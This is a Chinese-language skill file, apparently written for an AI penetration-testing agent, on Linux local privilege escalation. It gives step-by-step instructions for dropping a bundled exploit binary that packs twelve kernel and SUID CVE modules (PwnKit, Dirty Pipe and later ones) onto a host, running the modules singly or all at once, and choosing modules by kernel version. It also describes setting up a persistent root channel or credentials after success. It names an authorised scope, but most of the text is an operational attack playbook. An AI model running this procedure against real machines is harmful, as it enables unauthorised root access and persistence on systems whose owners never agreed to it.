---
name: linux-privesc
description: 拿到 Linux 主机低权限 shell / 普通用户身份后需要本地提权时调用——用随包 RootHawk 静态二进制（bin/root，集成 12 个内核/SUID CVE 模块：PwnKit、DirtyPipe、CopyFail、DirtyFrag、PinTheft、DirtyClone、BadEpoll、Fragnesia 等）逐项探测并落地 root；含备份、恢复与证据留痕纪律。
tags:
  cwe: [CWE-269, CWE-250, CWE-732]
  attack: [TA0004, T1068, T1548]
  class: [post-exploitation, privilege-escalation, linux, kernel]
---

# Linux 本地提权（RootHawk）

拿到低权限 shell 后，把「当前内核/发行版有什么可用的本地提权面」变成确定性的逐项尝试，
优先用随包静态二进制 `bin/root`（无依赖、单文件，可跨系统运行）。

## 0. 边界与前提

- 只在**授权靶机 / 授权范围内主机**上运行；先确认主机在任务 approved scope 内。
- 提权前先记录当前身份与环境：`id; uname -a; cat /etc/os-release; sudo -l 2>&1; find / -perm -4000 -type f 2>/dev/null`。
- page cache 类 CVE（CopyFail / DirtyFrag / Fragnesia / DirtyClone / act_pedit）会覆盖 `/usr/bin/su`，
  **执行前必须用 `-backup <路径>` 先备份 su**，失败后能恢复，避免把靶机搞坏。
- 每个 CVE 尝试前后落 fact：CVE 编号 / 内核版本 / 尝试结果 / 输出摘录 / 是否拿到 root。

## 1. 把二进制送到靶机

`bin/root` 是静态编译的 x86-64 ELF，无需目标机安装任何东西。落地方式按已有通道选一种：

```bash
# 有 shell 时用 base64 落盘（避免内容被截断/编码破坏）
base64 -w0 bin/root | xargs -I{} echo {} | tr -d '\n' > /tmp/root.b64   # 本地算 b64
# 目标机上：
cat /tmp/root.b64 | base64 -d > /tmp/root && chmod +x /tmp/root
```

或者用可用的上传通道（scp / http 拉取 / 内网文件共享）直接传 `bin/root`。
落地路径尽量放 `/tmp` 或 `/dev/shm`；命名避免与 `root` 账号混淆时可改名（如 `/tmp/rh`）。

## 2. 使用方法

```bash
./bin/root -help          # 帮助
./bin/root -list          # 列出当前集成的 CVE 模块
./bin/root -e <CVE>       # 执行指定 CVE 或别名
./bin/root -any           # 按列表顺序逐个尝试全部模块
./bin/root -v             # 尽量输出详细日志
```

关键参数：

| 参数 | 作用 |
|---|---|
| `-e <名称>` | 执行指定 CVE 或别名 |
| `-any` | 按顺序尝试全部模块（时间允许时） |
| `-pk <路径>` | 指定 CVE-2021-4034 使用的 pkexec 路径，默认 `/usr/bin/pkexec` |
| `-backup <路径>` | CVE-2026-31431 执行前把 su 备份到指定路径 |
| `-exec <路径>` | CVE-2026-31431 提权后执行指定程序而不是进入 su |

## 3. 集成模块矩阵

| CVE | 别名 | 类型/组件 | 适用线索 |
|---|---|---|---|
| CVE-2021-4034 | PwnKit | polkit pkexec | 有 `/usr/bin/pkexec` SUID（几乎必试） |
| CVE-2022-0847 | Dirty Pipe | 内核管道 | 内核 5.8 ~ 5.16 |
| CVE-2021-3560 | Polkit D-Bus 绕过 | polkit | 有 polkit、可发 D-Bus 请求 |
| CVE-2015-3246 | Userhelper | usermode userhelper SUID | 老发行版有 console.apps 配置 |
| CVE-2017-1000367 | Sudo LD_PRELOAD | sudo 环境变量 | 用户有 sudo 规则 + sudo < 1.8.20 |
| CVE-2026-31431 | Copy Fail | 内核 crypto/AF_ALG/algif_aead | 较新内核（5.8+）page cache 类 |
| CVE-2026-43284 | Dirty Frag / CopyFail2 | xfrm/esp shared skb frags | 有 NETLINK_XFRM / AF_ALG |
| CVE-2026-43494 | PinTheft | io_uring + RDS zerocopy | io_uring 可用 |
| CVE-2026-43503 | DirtyClone | XFRM ESP-in-UDP + page cache | 有 NETLINK_XFRM |
| CVE-2026-46242 | Bad Epoll | epoll 竞态 UAF | 内核 >= 6.4 |
| CVE-2026-46300 | Fragnesia | XFRM ESP-in-TCP coalesce | 需 user ns + AF_ALG + NETLINK_XFRM |
| CVE-2026-46331 | act_pedit partial COW | net/sched act_pedit | 有 tc / act_pedit |

## 4. 决策顺序

1. **先看内核与发行版**：`uname -r`、`cat /etc/os-release`。内核过老（< 3.0）或现代子系统缺失
   （无 AF_ALG / io_uring / user ns）时，page cache 类模块大多无效，优先试 SUID 类（PwnKit / Userhelper / Sudo）。
2. **有 pkexec 就先试 PwnKit**（`-e CVE-2021-4034`）——覆盖面最大、副作用最小。
3. **内核 5.8~5.16** 试 Dirty Pipe；**>= 6.4** 试 Bad Epoll。
4. **page cache 类**（31431 / 43284 / 46300 / 43503 / 46331）只在对应用户空间子系统存在时试，
   且必须先 `-backup`。注意部分新内核已 backport 写保护，会全部失败（正常，记录即可）。
5. 时间允许时直接 `-any` 跑全量，逐个记录结果。

## 5. 提权后与证据

- 提权成功拿到 root 后，用 `-exec` 或手搓方式落一个稳定的 root 通道/凭据，并记录
  `id; whoami; hostname; date` 的输出作为证据。
- 失败不反复硬试同一 CVE；换内核版本信息重新评估下一个候选。
- 全程记录：目标主机 / 内核版本 / CVE / 命令 / 输出摘录 / 时间，纳入 finding 证据链。
- 撤离时恢复 `-backup` 过的 su，清理 `/tmp` 落地的二进制与 b64 文件。
